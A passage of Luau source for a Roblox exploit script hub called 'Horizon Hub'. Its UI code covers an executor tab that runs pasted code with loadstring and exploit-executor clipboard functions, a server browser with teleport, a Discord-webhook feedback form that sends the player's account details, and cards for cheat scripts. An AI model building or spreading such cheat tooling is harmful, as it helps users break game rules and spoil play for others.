				CurrentExecutorTab = math.clamp(CurrentExecutorTab, 1, #ExecutorTabs)
				refreshExecutor()
			end)
		end

		task.defer(function()
			TabBar.CanvasSize = UDim2.new(0, TabLayout.AbsoluteContentSize.X + 10, 0, 0)
		end)

		local CodeBox = Instance.new("TextBox")
		CodeBox.Size = UDim2.new(1, -20, 0, 280)
		CodeBox.Position = UDim2.new(0, 10, 0, 50)
		CodeBox.BackgroundColor3 = activeTheme.Background
		CodeBox.TextColor3 = activeTheme.Text
		CodeBox.PlaceholderText = "-- paste or write Luau here"
		CodeBox.PlaceholderColor3 = activeTheme.MutedText
		CodeBox.Font = Enum.Font.Code
		CodeBox.TextSize = 13
		CodeBox.TextXAlignment = Enum.TextXAlignment.Left
		CodeBox.TextYAlignment = Enum.TextYAlignment.Top
		CodeBox.ClearTextOnFocus = false
		CodeBox.MultiLine = true
		CodeBox.Text = ExecutorTabs[CurrentExecutorTab].Code or ""
		CodeBox.TextWrapped = false
		CodeBox.Parent = ContentContainer
		Instance.new("UICorner", CodeBox).CornerRadius = UDim.new(0, 10)
		local pad = Instance.new("UIPadding")
		pad.PaddingTop = UDim.new(0, 10)
		pad.PaddingLeft = UDim.new(0, 10)
		pad.PaddingRight = UDim.new(0, 10)
		pad.Parent = CodeBox
		CodeBox:GetPropertyChangedSignal("Text"):Connect(function()
			ExecutorTabs[CurrentExecutorTab].Code = CodeBox.Text
		end)

		local BtnRow = Instance.new("Frame")
		BtnRow.Size = UDim2.new(1, -20, 0, 40)
		BtnRow.Position = UDim2.new(0, 10, 0, 340)
		BtnRow.BackgroundTransparency = 1
		BtnRow.Parent = ContentContainer
		local BtnLayout = Instance.new("UIListLayout")
		BtnLayout.FillDirection = Enum.FillDirection.Horizontal
		BtnLayout.Padding = UDim.new(0, 8)
		BtnLayout.Parent = BtnRow

		local function makeExecBtn(text, color, cb)
			local b = Instance.new("TextButton")
			b.Size = UDim2.new(0, 100, 0, 36)
			b.Text = text
			b.Font = Enum.Font.GothamBold
			b.TextSize = 12
			b.TextColor3 = Color3.fromRGB(255, 255, 255)
			b.BackgroundColor3 = color
			b.Parent = BtnRow
			Instance.new("UICorner", b).CornerRadius = UDim.new(0, 8)
			b.MouseButton1Click:Connect(function()
				PlaySoundEffect(AUDIO_CLICK, 0.4)
				cb()
			end)
			return b
		end

		makeExecBtn("EXECUTE", activeTheme.IsRainbow and RainbowColor or activeTheme.Accent, function()
			local code = CodeBox.Text
			if not code or #code:gsub("%s", "") < 1 then
				SendNotificationToast("Nothing to execute", "warning")
				return
			end
			task.spawn(function()
				local ok, err = pcall(function()
					local fn, le = loadstring(code)
					if not fn then error(le or "compile error") end
					fn()
				end)
				if ok then
					SendNotificationToast("Executed tab: " .. ExecutorTabs[CurrentExecutorTab].Name, "success")
					ClientConfig.ScriptsExecutedCount = (ClientConfig.ScriptsExecutedCount or 0) + 1
					pcall(SaveCurrentSettings)
				else
					SendNotificationToast("Execute failed — check console", "error")
					warn("[Horizon Executor]", err)
				end
			end)
		end)

		makeExecBtn("CLEAR", Color3.fromRGB(90, 90, 90), function()
			CodeBox.Text = ""
			ExecutorTabs[CurrentExecutorTab].Code = ""
		end)

		makeExecBtn("PASTE", Color3.fromRGB(52, 152, 219), function()
			local ok, clip = pcall(function()
				if getclipboard then return getclipboard() end
				if clipboard and clipboard.get then return clipboard.get() end
				return nil
			end)
			if ok and clip and #tostring(clip) > 0 then
				CodeBox.Text = tostring(clip)
				ExecutorTabs[CurrentExecutorTab].Code = CodeBox.Text
				SendNotificationToast("Pasted from clipboard", "success")
			else
				SendNotificationToast("Clipboard not available", "error")
			end
		end)

		makeExecBtn("COPY", Color3.fromRGB(46, 204, 113), function()
			if setclipboard then
				pcall(setclipboard, CodeBox.Text)
				SendNotificationToast("Copied to clipboard", "success")
			else
				SendNotificationToast("setclipboard not available", "error")
			end
		end)

		ContentContainer.CanvasSize = UDim2.new(0, 0, 0, 400)
		return
	end

	if CurrentCategory == "Servers" then
		GridLayout.Parent = nil
		EmptyNoticeLabel.Visible = false
		SearchBox.Visible = false
		FilterSelector.Visible = false

		local Header = Instance.new("TextLabel")
		Header.Text = "SERVER BROWSER"
		Header.Size = UDim2.new(1, -120, 0, 22)
		Header.Position = UDim2.new(0, 14, 0, 10)
		Header.Font = Enum.Font.GothamBold
		Header.TextSize = 14
		Header.TextColor3 = activeTheme.Text
		Header.TextXAlignment = Enum.TextXAlignment.Left
		Header.BackgroundTransparency = 1
		Header.Parent = ContentContainer

		local RefreshBtn = Instance.new("TextButton")
		RefreshBtn.Size = UDim2.new(0, 90, 0, 28)
		RefreshBtn.Position = UDim2.new(1, -104, 0, 8)
		RefreshBtn.Text = "REFRESH"
		RefreshBtn.Font = Enum.Font.GothamBold
		RefreshBtn.TextSize = 11
		RefreshBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
		RefreshBtn.BackgroundColor3 = activeTheme.IsRainbow and RainbowColor or activeTheme.Accent
		RefreshBtn.Parent = ContentContainer
		Instance.new("UICorner", RefreshBtn).CornerRadius = UDim.new(0, 8)

		local Status = Instance.new("TextLabel")
		Status.Size = UDim2.new(1, -20, 0, 18)
		Status.Position = UDim2.new(0, 14, 0, 36)
		Status.Font = Enum.Font.GothamSemibold
		Status.TextSize = 11
		Status.TextColor3 = activeTheme.MutedText
		Status.TextXAlignment = Enum.TextXAlignment.Left
		Status.BackgroundTransparency = 1
		Status.Text = "Loading servers..."
		Status.Parent = ContentContainer

		local List = Instance.new("Frame")
		List.Size = UDim2.new(1, -20, 0, 0)
		List.Position = UDim2.new(0, 10, 0, 60)
		List.BackgroundTransparency = 1
		List.Parent = ContentContainer
		local ListLayout = Instance.new("UIListLayout")
		ListLayout.Padding = UDim.new(0, 8)
		ListLayout.Parent = List

		local CurrentCard = Instance.new("Frame")
		CurrentCard.Size = UDim2.new(1, 0, 0, 0)
		CurrentCard.AutomaticSize = Enum.AutomaticSize.Y
		CurrentCard.BackgroundColor3 = activeTheme.Card
		CurrentCard.BorderSizePixel = 0
		CurrentCard.Parent = List
		Instance.new("UICorner", CurrentCard).CornerRadius = UDim.new(0, 10)
		local curPad = Instance.new("UIPadding")
		curPad.PaddingTop = UDim.new(0, 10)
		curPad.PaddingBottom = UDim.new(0, 10)
		curPad.PaddingLeft = UDim.new(0, 12)
		curPad.PaddingRight = UDim.new(0, 12)
		curPad.Parent = CurrentCard

		local curTitle = Instance.new("TextLabel")
		curTitle.Size = UDim2.new(1, 0, 0, 18)
		curTitle.BackgroundTransparency = 1
		curTitle.Font = Enum.Font.GothamBold
		curTitle.TextSize = 12
		curTitle.TextColor3 = activeTheme.Text
		curTitle.TextXAlignment = Enum.TextXAlignment.Left
		curTitle.Text = "THIS SERVER — " .. tostring(#Players:GetPlayers()) .. "/" .. tostring(Players.MaxPlayers)
		curTitle.Parent = CurrentCard

		local playersRow = Instance.new("Frame")
		playersRow.Size = UDim2.new(1, 0, 0, 0)
		playersRow.AutomaticSize = Enum.AutomaticSize.Y
		playersRow.Position = UDim2.new(0, 0, 0, 24)
		playersRow.BackgroundTransparency = 1
		playersRow.Parent = CurrentCard
		local pLayout = Instance.new("UIListLayout")
		pLayout.Padding = UDim.new(0, 4)
		pLayout.Parent = playersRow

		for _, plr in ipairs(Players:GetPlayers()) do
			local row = Instance.new("Frame")
			row.Size = UDim2.new(1, 0, 0, 36)
			row.BackgroundColor3 = activeTheme.Background
			row.BorderSizePixel = 0
			row.Parent = playersRow
			Instance.new("UICorner", row).CornerRadius = UDim.new(0, 6)

			local avatar = Instance.new("ImageLabel")
			avatar.Size = UDim2.new(0, 28, 0, 28)
			avatar.Position = UDim2.new(0, 6, 0.5, -14)
			avatar.BackgroundTransparency = 1
			avatar.Image = "https://www.roblox.com/headshot-thumbnail/image?userId=" .. tostring(plr.UserId) .. "&width=48&height=48&format=png"
			avatar.Parent = row
			Instance.new("UICorner", avatar).CornerRadius = UDim.new(1, 0)

			local name = Instance.new("TextLabel")
			name.Size = UDim2.new(1, -50, 1, 0)
			name.Position = UDim2.new(0, 42, 0, 0)
			name.BackgroundTransparency = 1
			name.Font = Enum.Font.GothamSemibold
			name.TextSize = 12
			name.TextColor3 = activeTheme.Text
			name.TextXAlignment = Enum.TextXAlignment.Left
			name.Text = plr.DisplayName .. " (@" .. plr.Name .. ")"
			name.Parent = row
		end

		local function loadServers()
			Status.Text = "Loading servers..."
			for _, ch in ipairs(List:GetChildren()) do
				if ch:IsA("Frame") and ch ~= CurrentCard then ch:Destroy() end
			end
			task.spawn(function()
				local ok, data = pcall(function()
					local url = "https://games.roblox.com/v1/games/" .. tostring(game.PlaceId) .. "/servers/Public?sortOrder=Asc&limit=50"
					return HttpService:JSONDecode(game:HttpGet(url))
				end)
				if not ok or not data or not data.data then
					Status.Text = "Failed to load servers (HTTP blocked or slow wifi)"
					return
				end
				local count = 0
				for _, server in ipairs(data.data) do
					if server.id == game.JobId then continue end
					count = count + 1
					local card = Instance.new("Frame")
					card.Size = UDim2.new(1, 0, 0, 64)
					card.BackgroundColor3 = activeTheme.Card
					card.BorderSizePixel = 0
					card.Parent = List
					Instance.new("UICorner", card).CornerRadius = UDim.new(0, 10)

					local playing = tonumber(server.playing) or 0
					local maxp = tonumber(server.maxPlayers) or 0
					local info = Instance.new("TextLabel")
					info.Size = UDim2.new(1, -100, 0, 40)
					info.Position = UDim2.new(0, 12, 0, 8)
					info.BackgroundTransparency = 1
					info.Font = Enum.Font.GothamSemibold
					info.TextSize = 12
					info.TextColor3 = activeTheme.Text
					info.TextXAlignment = Enum.TextXAlignment.Left
					info.TextYAlignment = Enum.TextYAlignment.Top
					info.TextWrapped = true
					local pingTxt = server.ping and ("  •  ping " .. tostring(math.floor(server.ping))) or ""
					info.Text = "Players: " .. tostring(playing) .. "/" .. tostring(maxp) .. pingTxt .. "\nJob: " .. tostring(server.id):sub(1, 18) .. "..."
					info.Parent = card

					local join = Instance.new("TextButton")
					join.Size = UDim2.new(0, 72, 0, 30)
					join.Position = UDim2.new(1, -84, 0.5, -15)
					join.Text = "JOIN"
					join.Font = Enum.Font.GothamBold
					join.TextSize = 12
					join.TextColor3 = Color3.fromRGB(255, 255, 255)
					join.BackgroundColor3 = (playing >= maxp) and Color3.fromRGB(80, 80, 80) or (activeTheme.IsRainbow and RainbowColor or activeTheme.Accent)
					join.AutoButtonColor = playing < maxp
					join.Parent = card
					Instance.new("UICorner", join).CornerRadius = UDim.new(0, 8)
					if playing < maxp then
						join.MouseButton1Click:Connect(function()
							PlaySoundEffect(AUDIO_CLICK, 0.4)
							pcall(function()
								game:GetService("TeleportService"):TeleportToPlaceInstance(game.PlaceId, server.id, LocalPlayer)
							end)
						end)
					end
				end
				Status.Text = tostring(count) .. " other servers found  •  player lists only available for your current server"
				task.defer(function()
					ContentContainer.CanvasSize = UDim2.new(0, 0, 0, ListLayout.AbsoluteContentSize.Y + 80)
				end)
			end)
		end

		RefreshBtn.MouseButton1Click:Connect(function()
			PlaySoundEffect(AUDIO_CLICK, 0.4)
			loadServers()
		end)
		loadServers()

		ContentContainer.CanvasSize = UDim2.new(0, 0, 0, 400)
		return
	end

	if CurrentCategory == "Feedback" then
		GridLayout.Parent = nil
		EmptyNoticeLabel.Visible = false
		SearchBox.Visible = false
		FilterSelector.Visible = false

		local SelectedFeedbackType = "Feedback"
		local TypeColors = {
			Feedback = Color3.fromRGB(46, 204, 113),
			Suggestion = Color3.fromRGB(52, 152, 219),
			Bug = Color3.fromRGB(231, 76, 60)
		}

		local MainCard = Instance.new("Frame")
		MainCard.Size = UDim2.new(1, -20, 0, 420)
		MainCard.Position = UDim2.new(0, 10, 0, 10)
		MainCard.BackgroundColor3 = activeTheme.Card
		MainCard.BorderSizePixel = 0
		MainCard.Parent = ContentContainer
		Instance.new("UICorner", MainCard).CornerRadius = UDim.new(0, 12)

		local Title = Instance.new("TextLabel")
		Title.Text = "SEND FEEDBACK"
		Title.Size = UDim2.new(1, -28, 0, 22)
		Title.Position = UDim2.new(0, 14, 0, 14)
		Title.Font = Enum.Font.GothamBold
		Title.TextSize = 14
		Title.TextColor3 = activeTheme.Text
		Title.TextXAlignment = Enum.TextXAlignment.Left
		Title.BackgroundTransparency = 1
		Title.Parent = MainCard

		local Sub = Instance.new("TextLabel")
		Sub.Text = "Report bugs, suggest scripts, or send general feedback to the Horizon team."
		Sub.Size = UDim2.new(1, -28, 0, 32)
		Sub.Position = UDim2.new(0, 14, 0, 38)
		Sub.Font = Enum.Font.GothamSemibold
		Sub.TextSize = 11
		Sub.TextColor3 = activeTheme.MutedText
		Sub.TextWrapped = true
		Sub.TextXAlignment = Enum.TextXAlignment.Left
		Sub.BackgroundTransparency = 1
		Sub.Parent = MainCard

		local TypeRow = Instance.new("Frame")
		TypeRow.Size = UDim2.new(1, -28, 0, 34)
		TypeRow.Position = UDim2.new(0, 14, 0, 78)
		TypeRow.BackgroundTransparency = 1
		TypeRow.Parent = MainCard

		local TypeLayout = Instance.new("UIListLayout")
		TypeLayout.FillDirection = Enum.FillDirection.Horizontal
		TypeLayout.Padding = UDim.new(0, 8)
		TypeLayout.Parent = TypeRow

		local typeButtons = {}
		for _, tName in ipairs({"Feedback", "Suggestion", "Bug"}) do
			local btn = Instance.new("TextButton")
			btn.Size = UDim2.new(0, 100, 0, 32)
			btn.Text = tName
			btn.Font = Enum.Font.GothamBold
			btn.TextSize = 12
			btn.TextColor3 = Color3.fromRGB(255, 255, 255)
			btn.BackgroundColor3 = (tName == SelectedFeedbackType) and TypeColors[tName] or activeTheme.Background
			btn.Parent = TypeRow
			Instance.new("UICorner", btn).CornerRadius = UDim.new(0, 8)
			typeButtons[tName] = btn
			btn.MouseButton1Click:Connect(function()
				PlaySoundEffect(AUDIO_CLICK, 0.4)
				SelectedFeedbackType = tName
				for name, b in pairs(typeButtons) do
					b.BackgroundColor3 = (name == SelectedFeedbackType) and TypeColors[name] or activeTheme.Background
				end
			end)
		end

		local MsgBox = Instance.new("TextBox")
		MsgBox.Size = UDim2.new(1, -28, 0, 180)
		MsgBox.Position = UDim2.new(0, 14, 0, 124)
		MsgBox.BackgroundColor3 = activeTheme.Background
		MsgBox.TextColor3 = activeTheme.Text
		MsgBox.PlaceholderText = "Write your message here..."
		MsgBox.PlaceholderColor3 = activeTheme.MutedText
		MsgBox.Font = Enum.Font.GothamSemibold
		MsgBox.TextSize = 13
		MsgBox.Text = ""
		MsgBox.TextXAlignment = Enum.TextXAlignment.Left
		MsgBox.TextYAlignment = Enum.TextYAlignment.Top
		MsgBox.TextWrapped = true
		MsgBox.ClearTextOnFocus = false
		MsgBox.MultiLine = true
		MsgBox.Parent = MainCard

		Instance.new("UICorner", MsgBox).CornerRadius = UDim.new(0, 8)
		local msgPad = Instance.new("UIPadding")
		msgPad.PaddingTop = UDim.new(0, 10)
		msgPad.PaddingLeft = UDim.new(0, 12)
		msgPad.PaddingRight = UDim.new(0, 12)
		msgPad.PaddingBottom = UDim.new(0, 10)
		msgPad.Parent = MsgBox

		local CharCount = Instance.new("TextLabel")
		CharCount.Size = UDim2.new(1, -28, 0, 18)
		CharCount.Position = UDim2.new(0, 14, 0, 308)
		CharCount.Font = Enum.Font.GothamSemibold
		CharCount.TextSize = 10
		CharCount.TextColor3 = activeTheme.MutedText
		CharCount.TextXAlignment = Enum.TextXAlignment.Right
		CharCount.BackgroundTransparency = 1
		CharCount.Text = "0 / 1000"
		CharCount.Parent = MainCard

		if PendingFeedbackPrefill then
			MsgBox.Text = PendingFeedbackPrefill
			PendingFeedbackPrefill = nil
			CharCount.Text = tostring(#MsgBox.Text) .. " / 1000"
		end
		if PendingFeedbackType then
			SelectedFeedbackType = PendingFeedbackType
			PendingFeedbackType = nil
			for name, b in pairs(typeButtons) do
				b.BackgroundColor3 = (name == SelectedFeedbackType) and TypeColors[name] or activeTheme.Background
			end
		end

		MsgBox:GetPropertyChangedSignal("Text"):Connect(function()
			local len = #MsgBox.Text
			if len > 1000 then
				MsgBox.Text = string.sub(MsgBox.Text, 1, 1000)
				len = 1000
			end
			CharCount.Text = tostring(len) .. " / 1000"
		end)

		local SubmitBtn = Instance.new("TextButton")
		SubmitBtn.Size = UDim2.new(1, -28, 0, 42)
		SubmitBtn.Position = UDim2.new(0, 14, 0, 340)
		SubmitBtn.Text = "SEND TO DISCORD"
		SubmitBtn.Font = Enum.Font.GothamBold
		SubmitBtn.TextSize = 14
		SubmitBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
		SubmitBtn.BackgroundColor3 = activeTheme.IsRainbow and RainbowColor or activeTheme.Accent
		SubmitBtn.Parent = MainCard
		Instance.new("UICorner", SubmitBtn).CornerRadius = UDim.new(0, 8)
		ApplyHoverAnimation(SubmitBtn, {
			BackgroundColor3 = Color3.fromRGB(255, 255, 255),
			TextColor3 = Color3.fromRGB(20, 20, 20)
		}, {
			BackgroundColor3 = activeTheme.IsRainbow and RainbowColor or activeTheme.Accent,
			TextColor3 = Color3.fromRGB(255, 255, 255)
		})

		local function getFeedbackRemaining()
			LoadFeedbackCooldown()
			local last = tonumber(ClientConfig.LastFeedbackSend) or 0
			local remaining = FEEDBACK_COOLDOWN_SEC - (os.time() - last)
			if remaining < 0 then remaining = 0 end
			return remaining
		end

		task.spawn(function()
			while MainCard and MainCard.Parent do
				local rem = getFeedbackRemaining()
				if rem > 0 and SubmitBtn.Text ~= "SENDING..." and SubmitBtn.Text ~= "SENT ✓" then
					SubmitBtn.Text = "WAIT " .. tostring(rem) .. "s"
				elseif rem <= 0 and (SubmitBtn.Text:find("WAIT") or SubmitBtn.Text == "FAILED") then
					SubmitBtn.Text = "SEND TO DISCORD"
				end
				task.wait(1)
			end
		end)

		SubmitBtn.MouseButton1Click:Connect(function()
			PlaySoundEffect(AUDIO_CLICK, 0.4)
			if SubmitBtn:GetAttribute("Busy") then return end
			local msg = MsgBox.Text
			if not msg or #msg:gsub("%s", "") < 5 then
				SendNotificationToast("Please write a longer message.", "warning")
				return
			end
			local remaining = getFeedbackRemaining()
			if remaining > 0 then
				SendNotificationToast("Cooldown: wait " .. tostring(remaining) .. "s before sending again.", "warning")
				return
			end
			SubmitBtn:SetAttribute("Busy", true)
			SubmitBtn.Text = "SENDING..."
			SubmitBtn.AutoButtonColor = false

			task.spawn(function()
				local avatarUrl = "https://www.roblox.com/headshot-thumbnail/image?userId=" .. tostring(LocalPlayer.UserId) .. "&width=420&height=420&format=png"
				local placeName = "Unknown"
				pcall(function()
					placeName = game:GetService("MarketplaceService"):GetProductInfo(game.PlaceId).Name
				end)

				local typeEmoji = ({Feedback = "💬", Suggestion = "💡", Bug = "🐛"})[SelectedFeedbackType] or "📩"
				local embedColor = ({Feedback = 3066993, Suggestion = 3447003, Bug = 15158332})[SelectedFeedbackType] or 3066993

				local payload = {
					username = "Horizon Hub",
					avatar_url = "https://www.roblox.com/headshot-thumbnail/image?userId=1&width=150&height=150&format=png",
					embeds = {{
						title = typeEmoji .. "  New " .. SelectedFeedbackType,
						description = "```\n" .. msg .. "\n```",
						color = embedColor,
						author = {
							name = LocalPlayer.DisplayName .. " (@" .. LocalPlayer.Name .. ")",
							icon_url = avatarUrl,
							url = "https://www.roblox.com/users/" .. tostring(LocalPlayer.UserId) .. "/profile"
						},
						thumbnail = {
							url = avatarUrl
						},
						fields = {
							{name = "👤 Username", value = "`" .. LocalPlayer.Name .. "`", inline = true},
							{name = "📛 Display Name", value = "`" .. LocalPlayer.DisplayName .. "`", inline = true},
							{name = "🆔 User ID", value = "`" .. tostring(LocalPlayer.UserId) .. "`", inline = true},
							{name = "🎮 Place", value = "`" .. placeName .. "`", inline = true},
							{name = "📌 Place ID", value = "`" .. tostring(game.PlaceId) .. "`", inline = true},
							{name = "🔑 Job ID", value = "`" .. tostring(game.JobId):sub(1, 18) .. "...`", inline = true},
							{name = "💻 Executor", value = "`" .. tostring((identifyexecutor and identifyexecutor()) or (getexecutorname and getexecutorname()) or "Unknown") .. "`", inline = true},
							{name = "📱 Device", value = "`" .. (IsMobileDevice and "Mobile" or "PC") .. "`", inline = true},
							{name = "🎨 Theme", value = "`" .. tostring(CurrentTheme) .. "`", inline = true},
						},
						footer = {
							text = "Horizon Hub • Feedback System",
							icon_url = avatarUrl
						},
						timestamp = os.date("!%Y-%m-%dT%H:%M:%SZ")
					}}
				}

				local ok = SendDiscordWebhook(payload)
				task.defer(function()
					if ok then
						SaveFeedbackCooldown(os.time())
						MsgBox.Text = ""
						CharCount.Text = "0 / 1000"
						SubmitBtn.Text = "SENT ✓"
						SendNotificationToast("Your " .. SelectedFeedbackType:lower() .. " was sent!", "success")
						task.wait(1.5)
					else
						SubmitBtn.Text = "FAILED"
						SendNotificationToast("Failed to send. Check your executor HTTP support.", "error")
						task.wait(1.8)
					end
					if SubmitBtn and SubmitBtn.Parent then
						SubmitBtn:SetAttribute("Busy", false)
						local rem = getFeedbackRemaining()
						if rem > 0 then
							SubmitBtn.Text = "WAIT " .. tostring(rem) .. "s"
						else
							SubmitBtn.Text = "SEND TO DISCORD"
						end
					end
				end)
			end)
		end)

		ContentContainer.CanvasSize = UDim2.new(0, 0, 0, 450)
		return
	end

	if CurrentCategory ~= "Home" and CurrentCategory ~= "Settings" and CurrentCategory ~= "Updates" and CurrentCategory ~= "Feedback" and CurrentCategory ~= "Executor" and CurrentCategory ~= "Servers" then
		SearchBox.Visible = true
		FilterSelector.Visible = true
		if not GridLayout.Parent then GridLayout.Parent = ContentContainer end

		local itemsRendered = 0
		
		local scriptsToRender = {}
		for _, scriptData in ipairs(MyCustomScripts) do
			local matchesCategory = false
			if CurrentCategory == "Favorites" then
				matchesCategory = ClientConfig.Favorites[scriptData.Name] == true
			else
				matchesCategory = (scriptData.Tag == CurrentCategory)
			end
			if matchesCategory then
				local include = true
				if CurrentFilterType == "Free" and not scriptData.IsFree then
					include = false
				elseif CurrentFilterType == "Paid" and scriptData.IsFree then
					include = false
				elseif CurrentFilterType == "Key System" and not scriptData.HasKey then
					include = false
				elseif CurrentFilterType == "No Key" and scriptData.HasKey then
					include = false
				end
				if include then
					table.insert(scriptsToRender, scriptData)
				end
			end
		end

		if searchFilter and searchFilter ~= "" then
			local filtered = {}
			local searchLower = searchFilter:lower()
			for _, scriptData in ipairs(scriptsToRender) do
				if scriptData.Name:lower():find(searchLower, 1, true) or (scriptData.Desc and scriptData.Desc:lower():find(searchLower, 1, true)) then
					table.insert(filtered, scriptData)
				end
			end
			scriptsToRender = filtered
		end

		if CurrentFilterType == "A-Z" then
			table.sort(scriptsToRender, function(a, b) return a.Name:lower() < b.Name:lower() end)
		elseif CurrentFilterType == "Z-A" then
			table.sort(scriptsToRender, function(a, b) return a.Name:lower() > b.Name:lower() end)
		end

		for _, scriptData in ipairs(scriptsToRender) do
			itemsRendered = itemsRendered + 1
			local cardFrame = Instance.new("Frame")
			cardFrame.Name = "ScriptCard_" .. itemsRendered
			cardFrame.Size = IsMobileDevice and UDim2.new(0, 240, 0, 200) or UDim2.new(0, 275, 0, 210)
			cardFrame.BackgroundColor3 = activeTheme.Card
			cardFrame.BorderSizePixel = 0
			cardFrame.Parent = ContentContainer
			Instance.new("UICorner", cardFrame).CornerRadius = UDim.new(0, 12)

			local cardStroke = Instance.new("UIStroke")
			cardStroke.Color = activeTheme.IsRainbow and RainbowColor or activeTheme.Stroke
			cardStroke.Thickness = 1
			cardStroke.Transparency = 0.65
			cardStroke.Parent = cardFrame

			AnimateCardEntrance(cardFrame)
			if itemsRendered % 5 == 0 then task.wait() end

			local favoriteBtn = Instance.new("TextButton")
			favoriteBtn.Name = "FavoriteBtn"
			favoriteBtn.Text = ClientConfig.Favorites[scriptData.Name] and "★" or "☆"
			favoriteBtn.Size = UDim2.new(0, 32, 0, 32)
			favoriteBtn.Position = UDim2.new(1, -42, 0, 10)
			favoriteBtn.Font = Enum.Font.GothamBold
			favoriteBtn.TextSize = 16
			favoriteBtn.TextColor3 = ClientConfig.Favorites[scriptData.Name] and Color3.fromRGB(255, 215, 0) or activeTheme.MutedText
			favoriteBtn.BackgroundColor3 = activeTheme.Background
			favoriteBtn.Parent = cardFrame
			Instance.new("UICorner", favoriteBtn).CornerRadius = UDim.new(0, 8)
			ApplyHoverAnimation(favoriteBtn, {BackgroundColor3 = Color3.fromRGB(40, 42, 40)}, {BackgroundColor3 = activeTheme.Background})

			local cardTitle = Instance.new("TextLabel")
			cardTitle.Name = "CardTitle"
			cardTitle.Text = scriptData.Name
			cardTitle.Size = UDim2.new(1, -55, 0, 36)
			cardTitle.Position = UDim2.new(0, 14, 0, 12)
			cardTitle.Font = Enum.Font.GothamBold
			cardTitle.TextSize = 14
			cardTitle.TextColor3 = activeTheme.Text
			cardTitle.TextXAlignment = Enum.TextXAlignment.Left
			cardTitle.TextYAlignment = Enum.TextYAlignment.Top
			cardTitle.TextWrapped = true
			cardTitle.TextTruncate = Enum.TextTruncate.AtEnd
			cardTitle.BackgroundTransparency = 1
			cardTitle.Parent = cardFrame

			local tagsFrame = Instance.new("Frame")
			tagsFrame.Size = UDim2.new(1, -28, 0, 22)
			tagsFrame.Position = UDim2.new(0, 14, 0, 52)
			tagsFrame.BackgroundTransparency = 1
			tagsFrame.Parent = cardFrame

			local tagsLayout = Instance.new("UIListLayout")
			tagsLayout.FillDirection = Enum.FillDirection.Horizontal
			tagsLayout.Padding = UDim.new(0, 6)
			tagsLayout.Parent = tagsFrame

			local freeTag = Instance.new("TextLabel")
			freeTag.Size = UDim2.new(0, 48, 0, 20)
			freeTag.Font = Enum.Font.GothamBold
			freeTag.TextSize = 10
			freeTag.Text = scriptData.IsFree and "FREE" or "PAID"
			freeTag.TextColor3 = scriptData.IsFree and Color3.fromRGB(46, 204, 113) or Color3.fromRGB(241, 196, 15)
			freeTag.BackgroundColor3 = scriptData.IsFree and Color3.fromRGB(20, 50, 30) or Color3.fromRGB(50, 40, 15)
			freeTag.Parent = tagsFrame
			Instance.new("UICorner", freeTag).CornerRadius = UDim.new(0, 5)

			if scriptData.HasKey then
				local keyTag = Instance.new("TextLabel")
				keyTag.Size = UDim2.new(0, 80, 0, 20)
				keyTag.Font = Enum.Font.GothamBold
				keyTag.TextSize = 10
				keyTag.Text = "KEY SYSTEM"
				keyTag.TextColor3 = Color3.fromRGB(231, 76, 60)
				keyTag.BackgroundColor3 = Color3.fromRGB(50, 20, 20)
				keyTag.Parent = tagsFrame
				Instance.new("UICorner", keyTag).CornerRadius = UDim.new(0, 5)
			else
				local noKeyTag = Instance.new("TextLabel")
				noKeyTag.Size = UDim2.new(0, 60, 0, 20)
				noKeyTag.Font = Enum.Font.GothamBold
				noKeyTag.TextSize = 10
				noKeyTag.Text = "NO KEY"
				noKeyTag.TextColor3 = Color3.fromRGB(52, 152, 219)
				noKeyTag.BackgroundColor3 = Color3.fromRGB(15, 30, 50)
				noKeyTag.Parent = tagsFrame
				Instance.new("UICorner", noKeyTag).CornerRadius = UDim.new(0, 5)
			end

			local catTag = Instance.new("TextLabel")
			catTag.Size = UDim2.new(0, 70, 0, 20)
			catTag.Font = Enum.Font.GothamBold
			catTag.TextSize = 10
			catTag.Text = scriptData.Tag or "Script"
			catTag.TextColor3 = activeTheme.MutedText
			catTag.BackgroundColor3 = activeTheme.Background
			catTag.Parent = tagsFrame
			Instance.new("UICorner", catTag).CornerRadius = UDim.new(0, 5)

			local cardDesc = Instance.new("TextLabel")
			cardDesc.Name = "CardDesc"
			cardDesc.Text = scriptData.Desc or ""
			cardDesc.Size = UDim2.new(1, -28, 0, 50)
			cardDesc.Position = UDim2.new(0, 14, 0, 82)
			cardDesc.Font = Enum.Font.GothamMedium
			cardDesc.TextSize = 12
			cardDesc.TextColor3 = activeTheme.MutedText
			cardDesc.TextWrapped = true
			cardDesc.TextXAlignment = Enum.TextXAlignment.Left
			cardDesc.TextYAlignment = Enum.TextYAlignment.Top
			cardDesc.BackgroundTransparency = 1
			cardDesc.Parent = cardFrame

			local executeBtn = Instance.new("TextButton")
			executeBtn.Name = "ExecuteBtn"
			executeBtn.Text = "EXECUTE"
			executeBtn.Size = UDim2.new(1, -100, 0, 38)
			executeBtn.Position = UDim2.new(0, 14, 1, -52)
			executeBtn.Font = Enum.Font.GothamBold
			executeBtn.TextSize = 13
			executeBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
			executeBtn.BackgroundColor3 = activeTheme.IsRainbow and RainbowColor or activeTheme.Accent
			executeBtn.Parent = cardFrame
			Instance.new("UICorner", executeBtn).CornerRadius = UDim.new(0, 8)
			ApplyHoverAnimation(executeBtn, {
				BackgroundColor3 = Color3.fromRGB(255, 255, 255),
				TextColor3 = Color3.fromRGB(20, 20, 20)
			}, {
				BackgroundColor3 = activeTheme.IsRainbow and RainbowColor or activeTheme.Accent,
				TextColor3 = Color3.fromRGB(255, 255, 255)
			})

			local reportBtn = Instance.new("TextButton")
			reportBtn.Name = "ReportBtn"
			reportBtn.Text = "⚠"
			reportBtn.Size = UDim2.new(0, 38, 0, 38)
			reportBtn.Position = UDim2.new(1, -52, 1, -52)
			reportBtn.Font = Enum.Font.GothamBold
			reportBtn.TextSize = 16
			reportBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
			reportBtn.BackgroundColor3 = Color3.fromRGB(180, 60, 60)
			reportBtn.Parent = cardFrame
			Instance.new("UICorner", reportBtn).CornerRadius = UDim.new(0, 8)
			reportBtn.MouseButton1Click:Connect(function()
				PlaySoundEffect(AUDIO_CLICK, 0.4)
				PendingFeedbackType = "Bug"
				PendingFeedbackPrefill = "Script report: " .. tostring(scriptData.Name) .. "\nCategory: " .. tostring(scriptData.Tag or "?") .. "\n\nDescribe the issue:\n"
				CurrentCategory = "Feedback"
				RenderScriptsViewEngine("")
